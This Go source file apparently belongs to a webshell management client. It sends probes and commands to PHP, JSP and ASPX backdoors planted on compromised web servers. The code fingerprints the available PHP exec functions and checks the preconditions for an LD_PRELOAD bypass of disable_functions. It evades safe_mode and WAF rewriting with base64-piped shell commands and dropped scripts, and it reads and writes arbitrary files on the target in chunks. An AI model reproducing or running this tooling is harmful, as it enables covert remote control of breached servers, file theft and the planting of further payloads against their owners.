			if caps.mail && caps.putenv {
				s.probeBypass(ctx, &info)
			} else {
				info.BypassNote = "mail()/putenv() 不全可用，LD_PRELOAD 绕过前提不满足"
			}
		}
		return info, nil
	case LangPHPCustomXOR:
		// 自定义 XOR 马：探针本身也走「junk|代码 → XOR → base64」裸 body。
		// 目标多是 PHP 5.1.6，这里刻意只用 PHP 5 语法（不用 ??、短数组）。
		m := newSentinel()
		body, err := s.post(ctx, url.Values{s.password: {`echo "` + m.start + `".(20+22)."` + m.end + `";`}}, 0)
		if err != nil {
			return info, err
		}
		if !strings.Contains(body, m.start+"42"+m.end) {
			return info, opError("probe", "自定义 XOR 探针哨兵未回显：密钥错误/协议不匹配，或响应被 WAF 改写。回显摘要: %q", excerpt(body, 200))
		}
		info.Kind, info.Lang, info.Variant = "http_php", LangPHPCustomXOR, "eval"
		s.variant = "eval"
		caps, err := s.probePHPCaps(ctx)
		if err != nil {
			return info, err
		}
		info.Funcs = caps.funcs
		info.Mail, info.Putenv = caps.mail, caps.putenv
		info.SafeMode = caps.safeMode
		s.safeMode = caps.safeMode
		info.ExecBlocked = !caps.execRan
		s.execBlocked = !caps.execRan
		s.SetFuncs(caps.funcs)
		s.mailOK, s.putenvOK = caps.mail, caps.putenv
		if len(caps.funcs) == 0 {
			info.DisableFunctions = true
			s.disableFuncs = true
			info.BypassNote = "exec 系全禁；自定义 XOR 马不发起 LD_PRELOAD 自动绕过探测"
		}
		return info, nil
	case "phpcmd":
		if err := s.probeEcho(ctx, "linux"); err != nil {
			return info, err
		}
		s.platform = "linux"
		info.Platform = "linux"
		info.Variant = "cmd"
		return info, nil
	case "jsp":
		if err := s.probeEcho(ctx, "linux"); err != nil {
			return info, err
		}
		s.platform = "linux"
		info.Platform = "linux"
		return info, nil
	case "aspx":
		if err := s.probeEcho(ctx, "windows"); err != nil {
			return info, err
		}
		s.platform = "windows"
		info.Platform = "windows"
		return info, nil
	}
	return info, opError("probe", "未支持的语言 %q", s.lang)
}

// echoProbeCommand 构造命令回显探针：linux 用 POSIX 算术展开 $((40+2))
// (cmd.exe 原样输出，不符）;windows 用 cmd 批处理的未定义变量展开为空
// (sh 原样输出 %VAR%，不符）。
func echoProbeCommand(m sentinel, platform string) (cmd, want string) {
	if platform == "windows" {
		return "echo " + m.start + "%ARTEX_PROBE_UNSET%" + m.end, m.start + m.end
	}
	return "echo " + m.start + "$((40+2))" + m.end + " 2>&1", m.start + "42" + m.end
}

// probeEcho 探测命令回显型马（phpcmd/JSP/ASPX)。探针带语言族特征，防 auto 探测互相误判。
func (s *HTTPShell) probeEcho(ctx context.Context, platform string) error {
	m := newSentinel()
	cmd, want := echoProbeCommand(m, platform)
	body, err := s.post(ctx, url.Values{s.password: {cmd}}, 0)
	if err != nil {
		return err
	}
	if !strings.Contains(body, want) {
		return opError("probe", "哨兵未回显：不是 %s 命令回显型一句话（探针协议不匹配），或响应被 WAF 改写。回显摘要: %q",
			strings.ToUpper(s.lang), excerpt(body, 200))
	}
	return nil
}

// phpCaps 是 PHP eval 马的能力指纹：可用执行函数 + mail/putenv 可用性。
type phpCaps struct {
	funcs    []string
	mail     bool
	putenv   bool
	safeMode bool
	execRan  bool // @exec("echo ...") 是否真的拿得到 stdout
}

// probePHPCaps 枚举目标 PHP 可用的命令执行函数（按优先级序）与 mail()/putenv()
// 可用性（LD_PRELOAD 绕过前提指纹，无害 function_exists 探针）。
func (s *HTTPShell) probePHPCaps(ctx context.Context) (phpCaps, error) {
	var caps phpCaps
	m := newSentinel()
	payload := `echo "` + m.start + `";` +
		`foreach(array("exec","shell_exec","system","passthru","mail","putenv") as $f){if(function_exists($f)){echo $f.",";}}` +
		`if(function_exists("ini_get")&&@ini_get("safe_mode")){echo "SAFEMODE,";}` +
		`@exec("whoami",$e);if(implode("",$e)!==""){echo "EXECRUN,";}` +
		`echo "` + m.end + `";`
	body, err := s.post(ctx, url.Values{s.password: {payload}}, 0)
	if err != nil {
		return caps, err
	}
	out, ok := m.extract(body)
	if !ok {
		return caps, opError("probe", "函数枚举哨兵缺失（疑似被 WAF 拦截/改写）。回显摘要: %q", excerpt(body, 200))
	}
	have := map[string]bool{}
	for _, f := range strings.Split(out, ",") {
		have[strings.TrimSpace(f)] = true
	}
	for _, f := range phpExecFuncs { // 按优先级序返回，而非目标枚举序
		if have[f] {
			caps.funcs = append(caps.funcs, f)
		}
	}
	caps.mail = have["mail"]
	caps.putenv = have["putenv"]
	caps.safeMode = have["SAFEMODE"]
	caps.execRan = have["EXECRUN"]
	return caps, nil
}

// Test 是接口要求的连通性检查：重发存活探针。加密马走 op=probe 加密探针。
func (s *HTTPShell) Test(ctx context.Context) error {
	if s.enc != nil {
		return s.enc.probe(ctx, 0)
	}
	switch s.lang {
	case "php", LangPHPCustomXOR:
		m := newSentinel()
		body, err := s.post(ctx, url.Values{s.password: {`echo "` + m.start + `".(20+22)."` + m.end + `";`}}, 0)
		if err != nil {
			return err
		}
		if !strings.Contains(body, m.start+"42"+m.end) {
			return opError("test", "哨兵未回显：马已失效或响应被拦截/改写。回显摘要: %q", excerpt(body, 200))
		}
		return nil
	default:
		return s.probeEcho(ctx, s.platform)
	}
}

// ---------------- 命令执行 ----------------

// needsScriptDrop 判定命令是否走「引号规避落盘」:含单引号/双引号/换行/反斜杠的
// 复杂命令，内联进哨兵包装层会被多层 shell 撕碎（PivotHub base.py:34-61 的教训:
// shlex.quote 产出 '"'"' 会提前终止外层双引号）。
func needsScriptDrop(cmd string) bool {
	return strings.ContainsAny(cmd, "'\"\n\\")
}

// scriptDrop 把命令 base64 后直接管道给 sh 执行：包装层只见
// `echo <b64> | base64 -d | sh`（无引号风险），命令本体不再被任何一层 shell
// 重新解析，也不依赖目标有可写临时目录。
//
// 旧实现先落盘到 /tmp 再 sh 文件；在 safe_mode / 只读 /tmp 的目标上重定向失败，
// 但 `echo <b64>` 仍会执行，导致 stdout 是 base64 包装层本身（任务 588 实测）。
func scriptDrop(cmd string) string {
	return "echo " + b64e([]byte(cmd)) + " | base64 -d | sh"
}

// Exec 执行一条 shell 命令。stderr 合并进 stdout(webshell 无法分离）。
// per-session 串行（复盘 R5)：同会话并发执行会经共享临时文件/交错回显串台，
// 哨兵因此误报「马失效」——同会话强制串行，会话间仍可并发。
func (s *HTTPShell) Exec(ctx context.Context, cmd string, timeout time.Duration) (string, string, error) {
	cmd = strings.TrimSpace(cmd)
	if cmd == "" {
		return "", "", opError("exec", "空命令")
	}
	s.execMu.Lock()
	defer s.execMu.Unlock()
	if s.lang == "aspx" {
		// Windows cmd 无 /bin/sh 与 base64 -d，维持内联（模板是 cmd /c 形态）。
		return s.execCmd(ctx, cmd, timeout)
	}
	// PHP safe_mode：escapeshellcmd 会把 | & ; < > 引号等全部转义，内联包装层
	// 根本到不了 shell（实测会原样回显 base64 包装）。这种目标改由 PHP 侧用
	// file_put_contents 落脚本再 `sh <文件>`，见 phpSafeModePayload。
	if needsScriptDrop(cmd) && !(s.isPHP() && s.safeMode) {
		cmd = scriptDrop(cmd)
	}
	if s.isPHP() {
		return s.execPHP(ctx, cmd, timeout, true)
	}
	return s.execSh(ctx, cmd, timeout)
}

// execSh 是 JSP(linux sh）路径：命令嵌进哨兵包装，一次 shell 解析。
func (s *HTTPShell) execSh(ctx context.Context, cmd string, timeout time.Duration) (string, string, error) {
	m := newSentinel()
	wrapped := "echo " + m.start + "; " + cmd + " 2>&1; echo " + m.end
	body, err := s.post(ctx, url.Values{s.password: {wrapped}}, timeout)
	if err != nil {
		return "", "", err
	}
	out, ok := m.extract(body)
	if !ok {
		return "", "", opError("exec", "回显缺失哨兵：命令可能被 WAF 拦截或马已失效。回显摘要: %q", excerpt(body, 400))
	}
	return strings.Trim(out, "\r\n"), "", nil
}

// execCmd 是 ASPX(windows cmd）路径。
func (s *HTTPShell) execCmd(ctx context.Context, cmd string, timeout time.Duration) (string, string, error) {
	m := newSentinel()
	wrapped := "echo " + m.start + "& " + cmd + " 2>&1 &echo " + m.end
	body, err := s.post(ctx, url.Values{s.password: {wrapped}}, timeout)
	if err != nil {
		return "", "", err
	}
	out, ok := m.extract(body)
	if !ok {
		return "", "", opError("exec", "回显缺失哨兵：命令可能被 WAF 拦截或马已失效。回显摘要: %q", excerpt(body, 400))
	}
	return strings.Trim(out, "\r\n"), "", nil
}

// phpExecPayload 生成指定函数的执行 payload（function_exists 守护：目标侧
// 函数被禁时落 NOFUNC 哨兵，而不是静默失败）。
func phpExecPayload(cmd, fn string, m sentinel, mergeStderr bool) string {
	c := `$c=base64_decode("` + b64e([]byte(cmd)) + `");`
	// safe_mode=1 时 escapeshellcmd 会把 `2>&1` 转义成字面参数，输出尾部会多出
	// "2>&1"；这种目标上只能放弃合并 stderr。
	cmdExpr := `$c`
	if mergeStderr {
		cmdExpr = `$c." 2>&1"`
	}
	body := `echo "NOFUNC";`
	switch fn {
	case "exec":
		body = `@exec(` + cmdExpr + `,$o);echo implode("\n",$o);`
	case "shell_exec":
		body = `echo @shell_exec(` + cmdExpr + `);`
	case "system":
		body = `@system(` + cmdExpr + `);`
	case "passthru":
		body = `@passthru(` + cmdExpr + `);`
	}
	return `echo "` + m.start + `";` + c +
		`if(function_exists("` + fn + `")){` + body + `}else{echo "NOFUNC";}` +
		`echo "\n` + m.end + `";`
}

// phpSafeModePayload 是 safe_mode 目标上的执行 payload。
//
// safe_mode 下 exec 系函数会先过 escapeshellcmd：`| & ; < > 引号 $() 反引号`
// 全部变成字面参数，任何内联包装（包括 base64 | sh）都会被原样回显。唯一可行
// 的路径是：PHP 自己 file_put_contents 写一个 .sh（file_put_contents 不受
// escapeshellcmd 影响），再 exec("sh <文件>") —— 这条命令只含字母/斜杠/点，
// 转义后仍然有效。脚本首行 `exec 2>&1` 把 stderr 并进 stdout，尽量保留原有语义。
//
// 目录顺序：dirname(__FILE__)（马所在目录，通常可写）→ getcwd() → sys_get_temp_dir()
// （PHP 5.1.6 没有该函数，用 function_exists 保护）。执行后 unlink，不落残留。
func phpSafeModePayload(cmd, fn string, m sentinel) string {
	var b [6]byte
	_, _ = rand.Read(b[:])
	name := ".artex_" + hex.EncodeToString(b[:]) + ".sh"
	script := "exec 2>&1\n" + cmd
	b64 := b64e([]byte(script))

	body := `echo "NOFUNC";`
	switch fn {
	case "exec":
		body = `@exec("sh ".$p,$o);echo implode("\n",$o);`
	case "shell_exec":
		body = `echo @shell_exec("sh ".$p);`
	case "system":
		body = `@system("sh ".$p);`
	case "passthru":
		body = `@passthru("sh ".$p);`
	}
	return `echo "` + m.start + `";` +
		`$dirs=array(@dirname(__FILE__),@getcwd(),(function_exists("sys_get_temp_dir")?@sys_get_temp_dir():""));` +
		`$p="";foreach($dirs as $d){if($p===""&&$d&&@is_dir($d)&&@is_writable($d)){$p=$d."/` + name + `";}}` +
		`if($p!==""&&@file_put_contents($p,base64_decode("` + b64 + `"))!==false){` + body + `@unlink($p);}else{echo "NOWRITE";}` +
		`echo "\n` + m.end + `";`
}

// execPHP 按记忆的可用函数执行；首选函数失败（被禁变化/拦截）时按优先级降级
// 重试，全部失败返回带语义的错误。allowReprobe 防止重探递归。
func (s *HTTPShell) execPHP(ctx context.Context, cmd string, timeout time.Duration, allowReprobe bool) (string, string, error) {
	if s.execBlocked {
		return "", "", opError("exec", "目标禁止 shell 命令执行（safe_mode_exec_dir / disable_functions）：session_exec 不可用。"+
			"请改用 session_eval 执行 PHP 代码（读文件/查版本/配置），或 session_read/session_write 读写文件")
	}
	funcs := s.Funcs()
	if len(funcs) == 0 {
		msg := "目标 PHP 禁用了 exec/shell_exec/system/passthru(disable_functions),session_exec 直执行不可用；文件读写仍可用"
		if s.bypass != "" {
			msg += "；已登记可用绕过路径 " + s.bypass + "(.so 已投递 " + s.bypassLib +
				"),但当前版本 session_exec 尚未接通绕过执行（留口，见 session/bypass.go)"
		}
		return "", "", opError("exec", "%s", msg)
	}
	var lastErr error
	for _, fn := range funcs {
		m := newSentinel()
		payload := ""
		if s.safeMode {
			payload = phpSafeModePayload(cmd, fn, m)
		} else {
			payload = phpExecPayload(cmd, fn, m, true)
		}
		body, err := s.post(ctx, url.Values{s.password: {payload}}, timeout)
		if err != nil {
			return "", "", err // 传输层失败不重试（马大概率已死）
		}
		out, ok := m.extract(body)
		if !ok {
			// 哨兵缺失：WAF 拦截或函数被禁导致 500/空回显。换下一个函数降级。
			lastErr = opError("exec", "函数 %s 回显缺失哨兵（可能被禁/疑似被 WAF 拦截）。回显摘要: %q", fn, excerpt(body, 400))
			continue
		}
		if strings.Contains(out, "NOFUNC") {
			lastErr = opError("exec", "function_exists(%s) 为假：该函数已被 disable_functions 禁用", fn)
			continue
		}
		return strings.Trim(out, "\r\n"), "", nil
	}
	// 全部记忆函数失败：重探一次（目标 php.ini 可能变了）,再按新清单试一轮。
	if allowReprobe {
		if caps, err := s.probePHPCaps(ctx); err == nil {
			s.SetFuncs(caps.funcs)
			s.mailOK, s.putenvOK = caps.mail, caps.putenv
			if len(caps.funcs) > 0 && !sameStrings(caps.funcs, funcs) {
				return s.execPHP(ctx, cmd, timeout, false)
			}
		}
	}
	if lastErr != nil {
		return "", "", lastErr
	}
	return "", "", opError("exec", "目标 PHP 禁用了全部命令执行函数（disable_functions)")
}

func sameStrings(a, b []string) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}

// ---------------- 文件操作 ----------------

// phpFileOp 发一个 PHP 文件操作 payload 并取哨兵内容（哨兵由调用方构造并传入）。
func (s *HTTPShell) phpFileOp(ctx context.Context, payload string, m sentinel, timeout time.Duration) (string, error) {
	body, err := s.post(ctx, url.Values{s.password: {payload}}, timeout)
	if err != nil {
		return "", err
	}
	out, ok := m.extract(body)
	if !ok {
		return "", opError("file", "文件操作回显缺失哨兵（可能被 WAF 拦截）。回显摘要: %q", excerpt(body, 300))
	}
	return out, nil
}

// ReadFile 读目标侧文件，按 ChunkSize 分块（base64 回传）。
func (s *HTTPShell) ReadFile(ctx context.Context, path string) ([]byte, error) {
	if strings.TrimSpace(path) == "" {
		return nil, opError("read", "path 为空")
	}
	if !s.isPHP() {
		return s.readFileShell(ctx, path)
	}
	var out []byte
	for offset := 0; ; offset += ChunkSize {
		m := newSentinel()
		payload := `echo "` + m.start + `";` +
			`$f=base64_decode("` + b64e([]byte(path)) + `");` +
			`$h=@fopen($f,"rb");if(!$h){echo "READFAIL";}` +
			`else{@fseek($h,` + fmt.Sprint(offset) + `);echo base64_encode(@fread($h,` + fmt.Sprint(ChunkSize) + `));@fclose($h);}` +
			`echo "\n` + m.end + `";`
		raw, err := s.phpFileOp(ctx, payload, m, 30*time.Second)
		if err != nil {
			return nil, err
		}
		if strings.Contains(raw, "READFAIL") {
			return nil, opError("read", "读取失败（文件不存在或无权限）: %s", path)
		}
		chunk, err := base64.StdEncoding.DecodeString(strings.TrimSpace(raw))
		if err != nil {
			return nil, opError("read", "回显 base64 解码失败（回显被污染）: %v", err)
		}
		out = append(out, chunk...)
		if len(chunk) < ChunkSize {
			return out, nil // 短块 = EOF
		}
	}
}

// readFileShell 是 JSP/ASPX 退化读路径：linux 用 dd 分块 + base64;windows 用 type。
func (s *HTTPShell) readFileShell(ctx context.Context, path string) ([]byte, error) {
	if s.platform == "windows" {
		stdout, _, err := s.execCmd(ctx, "type "+path, 30*time.Second)
		if err != nil {
			return nil, err
		}
		return []byte(stdout), nil
	}
	q := shellQuote(path)
	var out []byte
	for skip := 0; ; skip++ {
		stdout, _, err := s.execSh(ctx,
			fmt.Sprintf("dd if=%s bs=%d skip=%d 2>/dev/null | base64 -w0", q, ChunkSize, skip), 60*time.Second)
		if err != nil {
			return nil, err
		}
		chunk, derr := base64.StdEncoding.DecodeString(strings.TrimSpace(stdout))
		if derr != nil {
			return nil, opError("read", "回显 base64 解码失败: %v（原始摘要: %q)", derr, excerpt(stdout, 200))
		}
		out = append(out, chunk...)
		if len(chunk) < ChunkSize {
			return out, nil
		}
	}
}

// WriteFile 写目标侧文件，按 ChunkSize 分块 append(base64 密文直达目标侧解码）。
func (s *HTTPShell) WriteFile(ctx context.Context, path string, data []byte) error {
	if strings.TrimSpace(path) == "" {
		return opError("write", "path 为空")
	}
	if s.isPHP() {
		return s.writeFilePHP(ctx, path, data)
	}
	if s.platform == "windows" {
		return s.writeFileCmd(ctx, path, data)
	}
	return s.writeFileSh(ctx, path, data)
}

func (s *HTTPShell) writeFilePHP(ctx context.Context, path string, data []byte) error {
	if len(data) == 0 {
		data = []byte{} // 显式建空文件
	}
	for off := 0; off < len(data) || (off == 0 && len(data) == 0); off += ChunkSize {
		end := off + ChunkSize
		if end > len(data) {
			end = len(data)
		}
		chunk := data[off:end]
		flag := "0"
		if off > 0 {
			flag = "FILE_APPEND"
		}
		m := newSentinel()
		payload := `echo "` + m.start + `";` +
			`$r=@file_put_contents(base64_decode("` + b64e([]byte(path)) + `"),` +
			`base64_decode("` + b64e(chunk) + `"),` + flag + `);` +
			`echo ($r===false?"WRITEFAIL":"WRITEOK");` +
			`echo "\n` + m.end + `";`
		raw, err := s.phpFileOp(ctx, payload, m, 90*time.Second)
		if err != nil {
			return err
		}
		if strings.Contains(raw, "WRITEFAIL") {
			return opError("write", "写入失败（目录不可写）: %s（第 %d 块）", path, off/ChunkSize+1)
		}
		if !strings.Contains(raw, "WRITEOK") {
			return opError("write", "写入确认异常：目标回显 %q", excerpt(raw, 200))
		}
		if len(data) == 0 || end >= len(data) {
			return nil
		}
	}
	return nil
}

// writeFileSh 是 JSP(linux）路径：分块 echo b64 | base64 -d >> 目标。
//
// 每块都带一个成败哨兵。理由：execSh 只验证整体包装层的哨兵，命令本身的退出码
// 不进错误（stderr 本身就合进 stdout 了，无法区分）。实测后果：写一个不存在的
// 目录时 `> /usr/local/tomcat/hptest/x.jsp` 报 No such file or directory，但两层
// 哨兵都齐，WriteFile 返回 nil，上层以为写成了，接下来去 probe payload URL 拿 404，
// 排查方向直接跑偏到「目录与 URL 不同根」。（PHP 那档一直有 WRITEOK/WRITEFAIL，
// JSP 这档是漏的。）
func (s *HTTPShell) writeFileSh(ctx context.Context, path string, data []byte) error {
	q := shellQuote(path)
	for off := 0; off < len(data) || (off == 0 && len(data) == 0); off += ChunkSize {
		end := off + ChunkSize
		if end > len(data) {
			end = len(data)
		}
		op := ">"
		if off > 0 {
			op = ">>"
		}
		m := newSentinel()
		cmd := "echo " + b64e(data[off:end]) + " | base64 -d " + op + " " + q +
			" && echo " + m.start + "OK" + m.end + " || echo " + m.start + "FAIL" + m.end
		stdout, _, err := s.execSh(ctx, cmd, 90*time.Second)
		if err != nil {
			return err
		}
		if strings.Contains(stdout, m.start+"FAIL"+m.end) {
			return opError("write", "写入失败（目录不存在或不可写）： %s（第 %d 块）目标回显: %q",
				path, off/ChunkSize+1, excerpt(stdout, 200))
		}
		if !strings.Contains(stdout, m.start+"OK"+m.end) {
			return opError("write", "写入确认异常：目标回显 %q", excerpt(stdout, 200))
		}
		if len(data) == 0 || end >= len(data) {
			return nil
		}
	}
	return nil
}

// writeFileCmd 是 ASPX(windows）路径：无管道 base64，先把 b64 分块 append 到
// 临时文件，再 certutil -decode 一次成形，用完清理。
func (s *HTTPShell) writeFileCmd(ctx context.Context, path string, data []byte) error {
	var b [6]byte
	_, _ = rand.Read(b[:])
	tmp := "%TEMP%\\artex_" + hex.EncodeToString(b[:]) + ".b64"
	for off := 0; off < len(data) || (off == 0 && len(data) == 0); off += ChunkSize {
		end := off + ChunkSize
		if end > len(data) {
			end = len(data)
		}
		op := ">"
		if off > 0 {
			op = ">>"
		}
		if _, _, err := s.execCmd(ctx, "echo "+b64e(data[off:end])+" "+op+" "+tmp, 90*time.Second); err != nil {
			return err
		}
		if len(data) == 0 || end >= len(data) {
			break
		}
	}
	if _, _, err := s.execCmd(ctx, "certutil -decode -f "+tmp+" "+path+" &del /q "+tmp, 90*time.Second); err != nil {
		return opError("write", "certutil 解码落盘失败: %v", err)
	}
	return nil
}

// shellQuote 是 sh 单引号转义（路径）。
func shellQuote(p string) string {
	return "'" + strings.ReplaceAll(p, "'", `'\''`) + "'"
}
